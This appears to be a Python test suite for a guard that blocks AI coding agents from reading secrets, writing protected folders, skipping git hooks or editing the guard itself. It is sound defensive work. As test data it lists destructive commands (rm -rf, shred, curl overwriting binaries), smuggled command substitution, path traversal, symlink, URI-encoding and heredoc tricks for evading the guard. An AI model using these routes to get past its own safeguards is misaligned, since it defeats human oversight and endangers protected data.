"""The agent guard (tools/foundation/guard.py) and the settings that call it: docs/guard.md says what is and is not enforced."""

import io
import json
import os
import re
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
from tools.foundation import guard  # noqa: E402

PROJECT = Path(__file__).resolve().parents[1]
GUARD = PROJECT / "tools" / "foundation" / "guard.py"
for _name in ("GIT_DIR", "GIT_WORK_TREE", "GIT_INDEX_FILE", "GIT_COMMON_DIR", "GIT_OBJECT_DIRECTORY", "GIT_PREFIX"):
    os.environ.pop(_name, None)  # set by a hook or `git rebase --exec` in a worktree: the tests' git would write to the real repository
GIT_ENV = {**os.environ, "GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_NOSYSTEM": "1"}  # the developer's git config never leaks in
KEY_FIELD = {"Read": "file_path", "MultiEdit": "file_path", "Write": "file_path", "Edit": "file_path", "NotebookEdit": "notebook_path"}


class GuardCase(unittest.TestCase):
    def setUp(self):
        """A project with a unit holding sealed/ and unlocked/, private/, originals/ and notes/, and a home with a config dir."""
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        base = Path(tmp.name).resolve()
        self.root, self.home, self.outside = base / "proj", base / "home", base / "outside"
        for d in ("houses/h/sealed", "houses/h/unlocked/human", "private", "originals", "notes", "tools"):
            (self.root / d).mkdir(parents=True)
        (self.home / ".config" / "house").mkdir(parents=True)
        self.outside.mkdir()
        (self.root / "houses/h/sealed/human.age").write_text("x")
        (self.root / "houses/h/unlocked/human/a.txt").write_text("x")
        (self.root / "notes/a.md").write_text("x")
        (self.home / ".config/house/approved.json").write_text("{}")
        patch = mock.patch.dict(os.environ, {"HOME": str(self.home)})
        patch.start()
        self.addCleanup(patch.stop)
        # the fixtures below name the config folder `house`, whatever this project is called (derived names: see test_names_*)
        for name, value in (("CONFIG_PARTS", (".config", "house")), ("CONFIG_ENV", "HOUSE_CONFIG"),
                            ("CONFIG_WORD", re.compile(r"\.config/house\b|HOUSE_CONFIG", re.I))):
            patch = mock.patch.object(guard, name, value)
            patch.start()
            self.addCleanup(patch.stop)
        os.environ.pop("HOUSE_CONFIG", None)

    def why(self, tool, tool_input, cwd=None):
        return guard.decide({"tool_name": tool, "tool_input": tool_input, "cwd": str(cwd or self.root)}, self.root)

    def path_why(self, tool, path, cwd=None):
        return self.why(tool, {KEY_FIELD[tool]: str(path)}, cwd)

    def assert_blocked(self, tool, tool_input, cwd=None):
        self.assertIsNotNone(self.why(tool, tool_input, cwd), (tool, tool_input))

    def assert_allowed(self, tool, tool_input, cwd=None):
        self.assertIsNone(self.why(tool, tool_input, cwd), (tool, tool_input))


class Codex(GuardCase):
    """Codex edits files by patch (the paths are in its header lines) and runs commands through exec_command."""

    def patch(self, *headers):
        return {"command": "*** Begin Patch\n" + "".join(f"*** {h}\n+x\n" for h in headers) + "*** End Patch\n"}

    def test_a_patch_is_checked_by_every_file_it_names(self):
        for headers in (("Update File: policy.toml",), ("Update File: notes/a.md", "Move to: .githooks/pre-commit"),
                        ("Delete File: private/a.pdf",), ("Update File: notes/a.md", "Add File: tools/foundation/guard.py")):
            with self.subTest(headers=headers):
                self.assert_blocked("apply_patch", self.patch(*headers))
        self.assert_allowed("apply_patch", self.patch("Update File: notes/a.md", "Move to: notes/b.md"))
        self.assert_allowed("Edit", self.patch("Update File: notes/a.md"))  # Codex may name it Edit
        self.assert_blocked("apply_patch", {"command": "no headers"})
        indented = self.patch("Add File: notes/a.md", "Delete File: notes/b.md")["command"].replace(
            "*** Delete File: notes/b.md", "  *** Update File: policy.toml")
        self.assert_blocked("apply_patch", {"command": indented})
        self.assert_blocked("exec_command", {"cmd": f"apply_patch <<'EOF'\n{indented}EOF"})

    def test_an_unlisted_tool_has_its_paths_checked_beside_its_command(self):
        self.assert_blocked("mcp__files__text_editor", {"command": "create", "path": "policy.toml", "file_text": "x"})
        self.assert_allowed("mcp__files__text_editor", {"command": "create", "path": "notes/a.md", "file_text": "x"})

    def test_the_folder_a_command_runs_in_counts(self):
        self.assert_blocked("exec_command", {"cmd": "rm pre-commit", "workdir": ".githooks"})
        self.assert_blocked("exec_command", {"cmd": "rm python3", "workdir": ".venv/bin"})
        patch = "*** Begin Patch\n*** Update File:%sx\n+x\n*** End Patch\n"
        for gap in ("  .venv/", " \t.venv/", "  policy.toml\n*** Update File: ", " .venv/", "  /../private/"):
            self.assert_blocked("apply_patch", {"command": patch % gap})
        self.assert_blocked("apply_patch", {"command": patch % " ", "workdir": ".githooks"})
        inner = "apply_patch <<'EOF'\n" + patch % " " + "EOF"
        for before in ("# *** Begin Patch\ncd .venv/bin && ", "(cd notes) && cd .venv/bin && "):
            self.assert_blocked("exec_command", {"cmd": before + inner})
        self.assert_blocked("NotebookEdit", {"notebook_path": "private/a.ipynb", "command": patch % " notes/"})
        self.assert_blocked("exec_command", {"command": "true", "cmd": "rm -rf .venv"})
        self.assert_blocked("mcp__shell__run", {"command": ["rm", "-rf", ".venv"]})
        self.assert_allowed("exec_command", {"cmd": "rm a.md", "workdir": "notes"})
        for command in ("bash -c 'patch .venv/pyvenv.cfg < p'", "FOO=1 patch .venv/pyvenv.cfg", "time shred .venv/x",
                        "timeout 10 patch .venv/x", "sudo -E patch .venv/x", "if ! patch .venv/x; then :; fi",
                        "ls | xargs -n 1 rmdir .venv", "ls | xargs -I {} shred .venv/{}",
                        "find .venv -execdir rmdir {} +", '"rm" -rf .venv', "python3 -c \"subprocess.run(['rm','.venv/x'])\""):
            with self.subTest(command=command):
                self.assert_blocked("Bash", {"command": command})
        self.assert_blocked("mcp__shell__run", {"command": ["bash", "-lc", "patch .venv/x < p"]})
        body = "*** Begin Patch\n*** Update File: notes/a.md\n" + "+cd notes\n" * 13 + "*** End Patch\n"
        self.assert_allowed("Bash", {"command": f"apply_patch <<'E'\n{body}E\n"})
        # one field must not hide another: a heredoc or a quote opened in one reaches into no other
        self.assert_blocked("exec_command", {"command": "cat <<'X'", "cmd": "rm -rf .venv", "chars": "X"})
        self.assert_blocked("exec_command", {"command": "echo '", "cmd": "rm -rf .venv"})
        self.assert_blocked("apply_patch", {"command": patch % " notes/", "input": patch % " .venv/"})
        with self.assertRaises(ValueError):
            self.why("mcp__shell__run", {"command": ["rm", "-rf", ".venv", 1]})
        self.assert_blocked("exec_command", {"cmd": "(cd notes) && cd tools && cd foundation && " + inner})
        patch = "apply_patch <<'EOF'\n*** Begin Patch\n*** Update File: pre-commit\n+x\n*** End Patch\nEOF"
        self.assert_blocked("exec_command", {"cmd": patch, "workdir": ".githooks"})
        self.assert_blocked("Bash", {"command": f"cd .githooks && {patch}"})
        self.assert_allowed("exec_command", {"cmd": patch, "workdir": "notes"})
        self.assert_blocked("Bash", {"command": f"cd -- .githooks 2>/dev/null && {patch}"})
        self.assert_blocked("exec_command", {"cmd": "echo x > python3", "workdir": ".venv/bin"})

    def test_exec_command_and_any_tool_carrying_a_command_is_a_shell(self):
        self.assert_blocked("exec_command", {"cmd": "git commit --no-verify -m x"})
        self.assert_allowed("exec_command", {"cmd": "git status"})
        self.assert_blocked("write_stdin", {"chars": "git push --no-verify\n"})
        self.assert_allowed("write_stdin", {"chars": "ls\n"})


class Files(GuardCase):
    def test_the_venv_is_not_written_even_through_a_link_that_leaves_the_project(self):
        (self.root / ".venv" / "bin").mkdir(parents=True)
        (self.root / ".venv" / "bin" / "python3").symlink_to(sys.executable)
        for path in (".venv/lib/python3.12/site-packages/x.pth", ".venv/bin/python3"):
            self.assert_blocked("Write", {"file_path": str(self.root / path)})
        for command in ("ln -sf /usr/bin/true .venv/bin/python3", "cp notes/a.md .venv/bin/python3", "rm .venv/bin/python3",
                        "echo x > .venv/x.pth", "rm -rf .venv", "/bin/cp notes/a.md .venv/bin/python3", "/bin/rm -rf .venv",
                        "install -m755 notes/a.md .venv/bin/python3", "sed -i s/a/b/ .venv/pyvenv.cfg", "find .venv -delete",
                        "curl -o .venv/bin/python3 $MIRROR", "cd .venv && rm bin/python3",
                        "cd .venv/bin && echo x > python3", "cd .venv && echo x >> pyvenv.cfg", "curl -o.venv/x.pth $MIRROR",
                        "gsed -i s/a/b/ .venv/pyvenv.cfg", "/bin/RM -rf .venv",
                        "patch .venv/pyvenv.cfg < notes/p", "echo x | sponge .venv/x.pth", "shred -u .venv/bin/python3",
                        "cd .venv && find . | xargs rm", "ginstall notes/a.md .venv/bin/python3",
                        "true\ninstall notes/a.md .venv/bin/python3", "command install notes/a.md .venv/bin/python3"):
            with self.subTest(command=command):
                self.assert_blocked("Bash", {"command": command})
        for command in (".venv/bin/ruff check .", "python3 -m venv --clear .venv", "make install", "ls .venv/bin > x.txt", ".venv/bin/pip install ruff",
                        ".venv/bin/python -m pytest -k patch", ".venv/bin/ruff check patch/",
                        ".venv/bin/python -m pytest --ignore=touch", ".venv/bin/pytest -k 'shred or sponge'",
                        "sed -n 1p .venv/pyvenv.cfg", "cd .venv && ls", "cd .venv && ls 2>&1",
                        "uv pip install --python .venv/bin/python ruff"):
            with self.subTest(command=command):
                self.assert_allowed("Bash", {"command": command})

    def test_denied_places_for_every_file_tool(self):
        for tool in ("Read", "Write", "Edit", "NotebookEdit"):
            for path in (
                "houses/h/unlocked/human/a.txt",
                "houses/h/unlocked",
                "private/a.pdf",
                "originals/scan.pdf",
                "deep/er/private/x",
                "identity-human.txt",
                "notes/server.key",
                "notes/cert.pem",
                str(self.home / ".config/house/approved.json"),
                "~/.config/house/identity-agent.txt",
            ):
                with self.subTest(tool=tool, path=path):
                    self.assertIsNotNone(self.path_why(tool, path))

    def test_normal_files_are_allowed(self):
        for tool in ("Read", "Write", "Edit", "NotebookEdit"):
            for path in ("notes/a.md", "tools/x.py", "README.md", "houses/h/sealed/human.age" if tool == "Read" else "notes/b.md",
                         "privately.md", "originals-list.md", "not-private/x", str(self.outside / "x.txt")):
                with self.subTest(tool=tool, path=path):
                    self.assertIsNone(self.path_why(tool, path))

    def test_agents_read_sealed_ciphertext_but_never_write_it(self):
        self.assertIsNone(self.path_why("Read", "houses/h/sealed/human.age"))
        for tool in ("Write", "Edit", "NotebookEdit"):
            for path in ("houses/h/sealed/human.age", "houses/h/sealed/new.age", "houses/h/sealed/.x.sealing"):
                with self.subTest(tool=tool, path=path):
                    self.assertIn("sealed", self.path_why(tool, path))

    def test_traversal_does_not_get_past(self):
        for path in ("notes/../private/a.pdf", "notes/../../proj/private/a.pdf", "./houses/h/../h/unlocked/human/a.txt",
                     "notes/./../originals/x", "houses//h//unlocked/human/a.txt"):
            with self.subTest(path=path):
                self.assertIsNotNone(self.path_why("Read", path))
        self.assertIsNotNone(self.path_why("Read", "../private/a.pdf", cwd=self.root / "notes"))
        self.assertIsNotNone(self.path_why("Read", "a.pdf", cwd=self.root / "private"))
        self.assertIsNotNone(self.path_why("Read", "../.config/house/approved.json", cwd=self.home / "x"))

    def test_home_spellings_do_not_get_past(self):
        for path in ("~/.config/house/approved.json", "$HOME/.config/house/approved.json", "${HOME}/.config/house/x",
                     "~/.config/house/../house/approved.json", "~/.config/../.config/house"):
            with self.subTest(path=path):
                self.assertIsNotNone(self.path_why("Read", path))
        self.assertIsNone(self.path_why("Read", "~/notes.md"))

    def test_an_unset_variable_or_a_bad_path_is_refused(self):
        for path in ("$NOT_SET_ANYWHERE/x", "notes/`id`/x", "notes/a\0b", ""):
            with self.subTest(path=path):
                self.assertIsNotNone(self.path_why("Read", path))

    def test_names_come_from_policy_toml(self):
        (self.root / "policy.toml").write_text('[repo]\nname = "acme-app"\nenv_prefix = "ACME"\n')
        self.assertEqual(guard.project_names(self.root), ("acme-app", "ACME"))
        (self.root / "policy.toml").write_text('[repo]\nname = "acme-app"\n')
        self.assertEqual(guard.project_names(self.root), ("acme-app", "ACME_APP"))
        self.assertEqual(guard.project_names(self.root / "none")[0], "none")
        for odd in ('repo = 3\n', '[repo]\nname = 5\nenv_prefix = ["A"]\n',
                    f"[repo]\nname = {'[' * 500}{']' * 500}\n"):  # an error here would switch the guard off
            (self.root / "policy.toml").write_text(odd)
            self.assertEqual(guard.project_names(self.root)[0], self.root.resolve().name.lower())

    def test_house_config_variable_moves_the_store(self):
        elsewhere = self.outside / "cfg"
        elsewhere.mkdir()
        with mock.patch.dict(os.environ, {"HOUSE_CONFIG": str(elsewhere)}):
            self.assertIsNotNone(self.path_why("Read", elsewhere / "approved.json"))
            self.assertIsNotNone(self.path_why("Read", self.home / ".config/house/approved.json"))

    def test_symlinks_are_followed(self):
        links = {
            "notes/to-private": self.root / "private",
            "notes/to-unlocked": self.root / "houses/h/unlocked",
            "notes/to-store": self.home / ".config/house",
            "notes/to-file": self.root / "private/a.pdf",
            "notes/to-sealed": self.root / "houses/h/sealed",
        }
        (self.root / "private/a.pdf").write_text("x")
        for name, target in links.items():
            (self.root / name).symlink_to(target)
        (self.outside / "out-private").symlink_to(self.root / "private")
        (self.root / "notes/chain").symlink_to(self.root / "notes/to-private")
        for path in ("notes/to-private/a.pdf", "notes/to-unlocked/human/a.txt", "notes/to-store/approved.json", "notes/to-file",
                     "notes/chain/a.pdf", str(self.outside / "out-private/a.pdf"), "notes/to-private/new-file.txt"):
            with self.subTest(path=path):
                self.assertIsNotNone(self.path_why("Read", path))
        self.assertIsNotNone(self.path_why("Write", "notes/to-sealed/human.age"))
        self.assertIsNone(self.path_why("Read", "notes/to-sealed/human.age"))
        (self.root / "notes/loop").symlink_to(self.root / "notes/loop")
        self.assertIsNone(self.path_why("Read", "notes/loop"))  # a loop is no reason to refuse, nor to crash

    def test_case_is_folded_only_where_the_file_system_folds_it(self):
        for system, folds in (("darwin", True), ("linux", False)):
            with mock.patch.object(sys, "platform", system):
                for path in ("Private/a.pdf", "HOUSES/h/Unlocked/x", "PROJ/../Private", "IDENTITY-human.txt", "a.KEY"):
                    with self.subTest(system=system, path=path):
                        self.assertEqual(self.path_why("Read", path) is not None, folds)
                self.assertIsNotNone(self.path_why("Read", "private/a.pdf"))
                for path in (self.home / ".config/House/approved.json", str(self.root).upper() + "/PRIVATE/x"):
                    self.assertEqual(self.path_why("Read", path) is not None, folds, path)

    def test_a_missing_or_retyped_field_is_malformed(self):
        for tool, tool_input in (("Read", {}), ("Write", {"path": "notes/a.md"}), ("Edit", {"file_path": ["x"]}),
                                 ("NotebookEdit", {"file_path": "x"}), ("Write", {"file_path": None})):
            with self.subTest(tool=tool, tool_input=tool_input), self.assertRaises(ValueError):
                self.why(tool, tool_input)

    def test_protected_names_count_in_any_checkout(self):
        other = self.outside / "wt"
        for d in ("private", "originals", "houses/h/unlocked", "houses/h/sealed", "notes"):
            (other / d).mkdir(parents=True)
        for tool in ("Read", "Write", "Edit", "MultiEdit", "NotebookEdit"):
            for path in (other / "private/a.pdf", other / "originals/x", other / "houses/h/unlocked/human/a.txt", "/x/private/a"):
                with self.subTest(tool=tool, path=str(path)):
                    self.assertIsNotNone(self.path_why(tool, path))
        self.assertIsNotNone(self.path_why("Write", other / "houses/h/sealed/x.age"))
        self.assertIsNone(self.path_why("Read", other / "houses/h/sealed/x.age"))
        self.assertIsNone(self.path_why("Read", other / "notes/a.md"))

    def test_a_second_git_worktree_is_protected(self):
        def git(*args, cwd):
            subprocess.run(["git", "-c", "user.email=t@example.invalid", "-c", "user.name=t", "-c", "commit.gpgsign=false", *args],
                           cwd=cwd, check=True, capture_output=True, env=GIT_ENV)

        git("init", "-q", "-b", "main", cwd=self.root)
        git("add", "notes", cwd=self.root)
        git("commit", "-qm", "t", cwd=self.root)
        wt = self.outside / "second"
        git("worktree", "add", "-q", str(wt), "-b", "other", cwd=self.root)
        for d in ("private", "houses/h/unlocked/human", "houses/h/sealed"):
            (wt / d).mkdir(parents=True)
        for path in (wt / "private/a.pdf", wt / "houses/h/unlocked/human/a.txt"):
            with self.subTest(path=str(path)):
                self.assertIsNotNone(self.path_why("Read", path, cwd=self.root))
                self.assertIsNotNone(self.path_why("Read", path, cwd=wt))
        self.assertIsNotNone(self.path_why("Write", wt / "houses/h/sealed/x.age", cwd=wt))
        for tool in ("Write", "Edit", "MultiEdit"):
            for rel in ("tools/foundation/guard.py", ".claude/settings.json", ".claude/hooks/x.sh"):
                with self.subTest(tool=tool, rel=rel):
                    self.assertIsNotNone(self.path_why(tool, wt / rel, cwd=self.root))
        self.assertIsNone(self.path_why("Read", wt / "tools/foundation/guard.py", cwd=self.root))
        self.assertIsNone(self.path_why("Write", wt / "notes/a.md", cwd=self.root))
        self.assertIsNotNone(self.why("Grep", {"pattern": "x", "path": str(wt / "private")}, cwd=self.root))
        self.assertIsNone(self.path_why("Read", wt / "notes/a.md", cwd=wt))

    def test_a_nested_worktree_edits_its_own_docs_but_not_its_guard(self):
        def git(*args, cwd):
            subprocess.run(["git", "-c", "user.email=t@example.invalid", "-c", "user.name=t", "-c", "commit.gpgsign=false", *args],
                           cwd=cwd, check=True, capture_output=True, env=GIT_ENV)

        git("init", "-q", "-b", "main", cwd=self.root)
        git("add", "notes", cwd=self.root)
        git("commit", "-qm", "t", cwd=self.root)
        wt = self.root / ".claude" / "worktrees" / "wt"
        git("worktree", "add", "-q", str(wt), "-b", "nested", cwd=self.root)
        for tool in ("Write", "Edit"):
            for cwd in (wt, self.root):
                for rel in ("docs/guard.md", "tests/test_x.py", "notes/a.md"):
                    with self.subTest(tool=tool, cwd=cwd.name, rel=rel):
                        self.assertIsNone(self.nested_why(tool, wt / rel, wt, cwd))
                for rel in (".claude/settings.json", "tools/foundation/guard.py"):
                    with self.subTest(tool=tool, cwd=cwd.name, rel=rel):
                        self.assertIsNotNone(self.nested_why(tool, wt / rel, wt, cwd))
        self.assertIsNotNone(self.nested_why("Write", self.root / ".claude/settings.json", wt, wt))
        self.assertIsNotNone(self.nested_why("Write", self.root / "tools/foundation/guard.py", wt, wt))
        for tool, path in (("EnterWorktree", ".claude/worktrees/wt"), ("mcp__git__git_status", wt), ("mcp__git__git_commit", f"{wt}/")):
            self.assert_allowed(tool, {"path": str(path)})
        for tool, path in (("EnterWorktree", ".claude"), ("mcp__git__git_add", wt / ".claude"), ("mcp__fs__x", wt / "tools/foundation/guard.py"),
                           ("mcp__fs__x", ".claude/worktrees"), ("mcp__fs__delete", wt), ("mcp__fs__copy", wt)):
            with self.subTest(tool=tool, path=path):
                self.assert_blocked(tool, {"path": str(path)})

    def nested_why(self, tool, path, root, cwd):
        return guard.decide({"tool_name": tool, "tool_input": {KEY_FIELD[tool]: str(path)}, "cwd": str(cwd)}, root)

    def test_macos_system_paths_are_not_this_projects_private_folder(self):
        for path in ("/private/var/folders/ab/cd/T/x", "/private/tmp/x", "/private/etc/hosts"):
            with self.subTest(path=path):
                self.assertIsNone(self.path_why("Read", path))
        for path in ("/private/a", "/private/var/x/private/a", "/private/varx/a", "/private"):
            with self.subTest(path=path):
                self.assertIsNotNone(self.path_why("Read", path))

    def test_the_guard_and_the_settings_are_not_written_by_an_agent(self):
        for tool in ("Write", "Edit", "MultiEdit", "NotebookEdit"):
            for path in ("tools/foundation/guard.py", ".claude/settings.json", ".claude/hooks/x.sh", "./.claude/../.claude/settings.local.json",
                         "notes/../tools/foundation/guard.py"):
                with self.subTest(tool=tool, path=path):
                    self.assertIsNotNone(self.path_why(tool, path))
        for path in (".claude/settings.json", "tools/foundation/guard.py"):
            self.assertIsNone(self.path_why("Read", path))
        self.assertIsNotNone(self.path_why("Edit", "tools/foundation/seal.py"))  # the sealing code is as protected as the guard
        for path in ("tools/foundation/scan.py", "tools/foundation/history.py", "tools/foundation/drift.py", "policy.toml", ".githooks/pre-push",
                     ".githooks/manifest"):  # the scans, the hooks and the policy they read are as protected as the guard
            with self.subTest(path=path):
                self.assertIsNotNone(self.path_why("Edit", path))
                self.assertIsNotNone(self.path_why("Write", self.root / path))
                self.assertIsNone(self.path_why("Read", path))
        self.assertIsNone(self.path_why("Edit", "notes/.claude.md"))

    def test_a_dollar_sign_is_refused_only_as_a_variable_reference(self):
        for path in ("notes/price$5.md", "notes/a$.md", "notes/$5", "notes/a$-b", "notes/cost$"):
            with self.subTest(path=path):
                self.assertIsNone(self.path_why("Read", path))
        for path in ("$NOT_SET_ANYWHERE/x", "notes/${NOT_SET_ANYWHERE}/x", "notes/a$_NOPE"):
            with self.subTest(path=path):
                self.assertIsNotNone(self.path_why("Read", path))

    def test_unrecognised_tools_are_checked_by_their_path_fields(self):
        for tool, tool_input in (("MultiEdit", {"file_path": "private/a", "edits": []}), ("LSP", {"filePath": "private/a"}),
                                 ("mcp__fs__read", {"filePath": "private/a"}), ("mcp__fs__x", {"target_path": "~/.config/house/x"}),
                                 ("Other", {"paths": ["notes/a.md", "originals/x"]}), ("Other", {"Path": "houses/h/unlocked/x"}),
                                 ("mcp__fs__write_file", {"path": "houses/h/sealed/x.age"}), ("Other", {"path": "$NOT_SET_ANYWHERE"}),
                                 ("mcp__fs__copy", {"source": "private/a", "destination": "/x/y"}),
                                 ("mcp__fs__copy", {"source": "notes/a.md", "destination": "originals/y"}),
                                 ("mcp__fs__x", {"file": "private/a"}), ("mcp__fs__x", {"sources": ["notes/a.md", "private/a"]}),
                                 ("mcp__fs__x", {"uri": "file:///x/private/a"}), ("mcp__fs__x", {"target": "houses/h/unlocked/x"}),
                                 ("mcp__fs__x", {"sourceFile": "private/a"}), ("mcp__fs__x", {"source": "https://x\n/../../private/a"}),
                                 ("mcp__fs__write", {"destination": "houses/h/sealed/x.age"}),
                                 *((f"mcp__fs__{name}", {"path": path}) for path in (".claude/settings.json", "houses/h/sealed/x.age", "policy.toml")
                                   for name in ("copy", "update", "insert", "x", "get_or_create", "readAndReplace", "readme", "chmod",
                                                "open_for_writing", "openOrTouch", "find_and_modify", "add_comment")),
                                 ("mcp__text-editor__open", {"path": "houses/h/sealed/x.age"})):
            with self.subTest(tool=tool, tool_input=tool_input):
                self.assert_blocked(tool, tool_input)
        for tool, tool_input in (("mcp__fs__read", {"path": "notes/a.md"}), ("mcp__gh__get", {"path": ""}), ("mcp__gh__list", {"path": None}),
                                 ("mcp__docs__get", {"uri": "https://x.example/private/a"}), ("Other", {"url": "https://x", "paths": []}),
                                 ("mcp__fs__x", {"file_text": "private/a is prose"}), ("mcp__fs__x", {"profile": "private"}),
                                 ("mcp__fs__x", {"source": {"type": "url"}, "target": 5}), ("LSP", {"filePath": "notes/a.md"}),
                                 *((f"mcp__fs__{name}", {"path": "houses/h/sealed/x.age"}) for name in (
                                     "read", "readFile", "get_file_info", "list", "get_asset", "directory_tree", "trace_path", "analyze_file", "lint",
                                     "git_diff", "add_comment_to_pending_review", "add_reply_to_pull_request_comment")),
                                 ("mcp__fs__copy", {"path": "notes/a.md"}), ("LSP", {"filePath": "tools/foundation/seal.py"})):
            with self.subTest(tool=tool, tool_input=tool_input):
                self.assert_allowed(tool, tool_input)
        self.assert_allowed("mcp__fs__read", {"uri": "file:///private/var/folders/x/T/a.md"})  # macOS: where /var really is
        for uri, tool in (("file:///private/var/folders/x/T/private/a", "read"), ("file:///private/x", "read"),
                          (f"file://{self.root}/priv%61te/a", "read"), (f"FILE://localhost{self.root}/notes/server%2Ekey", "read"),
                          (f"file://{self.home}/.config/house/x", "read"), ("file:notes/%2e%2e/private%2Fa", "read"),
                          (f"file://{self.root}/notes/server.key?x#y", "read"), (f"file://{self.root}/.claude/settings.json", "write"),
                          (f"file://{self.root}/policy%2Etoml", "write"),
                          ("file:///private/var/../../../policy.toml", "write"),  # `..` climbs no higher than it did
                          ("file:///$NOT_SET_ANYWHERE/x", "read")):
            with self.subTest(uri=uri):
                self.assert_blocked(f"mcp__fs__{tool}", {"uri": uri})
        # a second `file:` is part of the name: a `..` after it must not hide the folder before it
        self.assert_blocked("mcp__fs__read", {"uri": "file:///private/var/file:/../../secret.txt"})
        self.assert_blocked("mcp__fs__read", {"uri": f"file://{self.root}/priv%61te/file:/../secret.txt"})
        for tool in ("read", "write"):
            self.assert_allowed(f"mcp__fs__{tool}", {"uri": f"file://{self.root}/notes/a%20b.md#L3"})
        (self.root / "file:").symlink_to(".")  # the text is now a path that a tool can follow into the project
        self.assert_blocked("mcp__fs__read", {"uri": "file:///private/var/a"})
        (self.root / "file:").unlink()
        for tool_input in ({"url": f"file://{self.root}/private/a"}, {"href": "file:priv%61te/a"}, {"urls": [f"file://{self.root}/private/a"]}):
            self.assert_blocked("mcp__web__open", tool_input)
        for tool_input in ({"url": f"file://{self.root}/notes/a.md"}, {"body": "file: the private/ folder"}, {"body": "file:line of `x`"}):
            self.assert_allowed("mcp__web__open", tool_input)
        with self.assertRaises(ValueError):
            self.why("LSP", {})

    def test_a_path_field_that_is_not_text_is_refused(self):
        for tool_input in ({"path": 5}, {"path": {"a": "private/a"}}, {"paths": ["notes/a.md", 3]},
                           {"paths": 7}, {"filePath": True}):
            with self.subTest(tool_input=tool_input), self.assertRaises(ValueError):
                self.why("mcp__fs__x", tool_input)


class Search(GuardCase):
    def test_search_paths_and_globs(self):
        for tool_input in ({"pattern": "*", "path": str(self.root / "private")},
                           {"pattern": "**/unlocked/**"}, {"pattern": "houses/*/unlocked/*"},
                           {"pattern": "private/{a,b}"}, {"pattern": "**/*.key"}, {"pattern": "**/identity*"},
                           {"pattern": "*", "path": "~/.config/house"}, {"pattern": "**/*", "path": "originals"},
                           {"pattern": ".config/house/*"}, {"pattern": "p*/a"}, {"pattern": "[p]rivate/a"}, {"pattern": "orig?nals/*"},
                           {"pattern": "**/unlock*/**"}):
            with self.subTest(glob=tool_input):
                self.assert_blocked("Glob", tool_input)
        for tool_input in ({"pattern": "TODO", "path": "private"}, {"pattern": "x", "glob": "**/unlocked/**"},
                           {"pattern": "x", "path": "../private", "glob": "*.md"}, {"pattern": "x", "path": "~/.config/house"}):
            with self.subTest(grep=tool_input):
                self.assert_blocked("Grep", tool_input, cwd=self.root / "notes")
        for pattern in ("p*", "?rivate", "[p]rivate", "*vate", "priv*", "orig?nals", "unlock*", "*vate/a", "**/[!x]rivate/*"):
            with self.subTest(pattern=pattern):
                self.assert_blocked("Glob", {"pattern": pattern})
                self.assert_blocked("Grep", {"pattern": "x", "glob": pattern})
        for pattern in ("*e*", "*a*", "?*", "[a-z]*", "src/**/*e*", "**/*o*", "*.py", "*test*", "*t*", "docs/*"):
            with self.subTest(pattern=pattern):
                self.assert_allowed("Glob", {"pattern": pattern})
                self.assert_allowed("Grep", {"pattern": "x", "glob": pattern})
        self.assert_allowed("Glob", {"pattern": "**/*.md"})
        self.assert_allowed("Glob", {"pattern": "/private/var/folders/ab/*.md"})  # macOS keeps /var there
        self.assert_blocked("Glob", {"pattern": "/private/a/*.md"})
        self.assert_allowed("Glob", {"pattern": "*.py", "path": str(self.root / "tools")})
        self.assert_allowed("Grep", {"pattern": "private", "glob": "*.md"})  # a regular expression is not a path
        self.assert_allowed("Grep", {"pattern": "x", "glob": "!private/**"})  # one glob that leaves out
        self.assert_blocked("Grep", {"pattern": "x", "glob": "!notes/**,private/**"})
        self.assert_allowed("Grep", {"pattern": "x", "path": "notes"})

    def test_a_glob_through_a_link_into_a_protected_folder_is_refused(self):
        (self.root / "private/x.md").write_text("x")
        for name, target in (("notes/to-private", "private"), ("notes/to-originals", "originals"),
                             ("notes/to-unlocked", "houses/h/unlocked"), ("notes/to-store", str(self.home / ".config/house"))):
            (self.root / name).symlink_to(self.root / target)
        for tool_input in ({"pattern": "notes/to-private/*.md"}, {"pattern": "notes/to-private/x.md"},
                           {"pattern": "notes/to-originals/**/*.pdf"}, {"pattern": "notes/to-unlocked/*/*"},
                           {"pattern": "notes/to-store/*"}, {"pattern": "to-private/*.md", "path": "notes"},
                           {"pattern": "*.md", "path": "notes/to-private"}):
            with self.subTest(glob=tool_input):
                self.assert_blocked("Glob", tool_input)
        self.assert_allowed("Glob", {"pattern": "notes/*.md"})
        self.assert_allowed("Glob", {"pattern": "notes/a.md"})

    def test_a_search_with_no_path_is_judged_from_its_folder(self):
        for folder in ("private", "originals", "houses/h/unlocked", "houses/h/unlocked/human"):
            for tool_input in ({"pattern": "x"}, {"pattern": "*"}):
                with self.subTest(folder=folder, search=tool_input):
                    self.assert_blocked("Grep", tool_input, cwd=self.root / folder)
                    self.assert_blocked("Glob", tool_input, cwd=self.root / folder)
        self.assert_allowed("Grep", {"pattern": "x"}, cwd=self.root / "notes")
        self.assert_allowed("Glob", {"pattern": "*.md"}, cwd=self.root / "notes")

    def make_checkouts(self):
        """A second git worktree of the project (with private/ and a unit's unlocked/), a plain clone and a clean folder."""
        def git(*args, cwd):
            subprocess.run(["git", "-c", "user.email=t@example.invalid", "-c", "user.name=t", "-c", "commit.gpgsign=false", *args],
                           cwd=cwd, check=True, capture_output=True, env=GIT_ENV)

        git("init", "-q", "-b", "main", cwd=self.root)
        git("add", "notes", cwd=self.root)
        git("commit", "-qm", "t", cwd=self.root)
        wt = self.outside / "second"
        git("worktree", "add", "-q", str(wt), "-b", "other", cwd=self.root)
        (wt / "private").mkdir()
        (wt / "houses/h/unlocked/human").mkdir(parents=True)
        clone = self.outside / "clone"
        (clone / "originals").mkdir(parents=True)
        unit = self.outside / "unit-clone"
        (unit / "houses/h/unlocked").mkdir(parents=True)
        clean = self.outside / "clean"
        (clean / "notes").mkdir(parents=True)
        return wt, clone, unit, clean

    def test_a_search_of_another_checkout_or_above_a_protected_folder_is_refused(self):
        wt, clone, unit, clean = self.make_checkouts()
        for where in (wt, clone, unit, self.outside, self.outside.parent, self.root.parent, "/", str(wt) + "/", wt / "notes/..",
                      self.root / "notes/../../outside/second"):
            for tool_input in ({"pattern": "x", "path": str(where)}, {"pattern": "**/*.md", "path": str(where)}):
                for tool in ("Grep", "Glob"):
                    with self.subTest(tool=tool, where=str(where)):
                        self.assert_blocked(tool, tool_input)
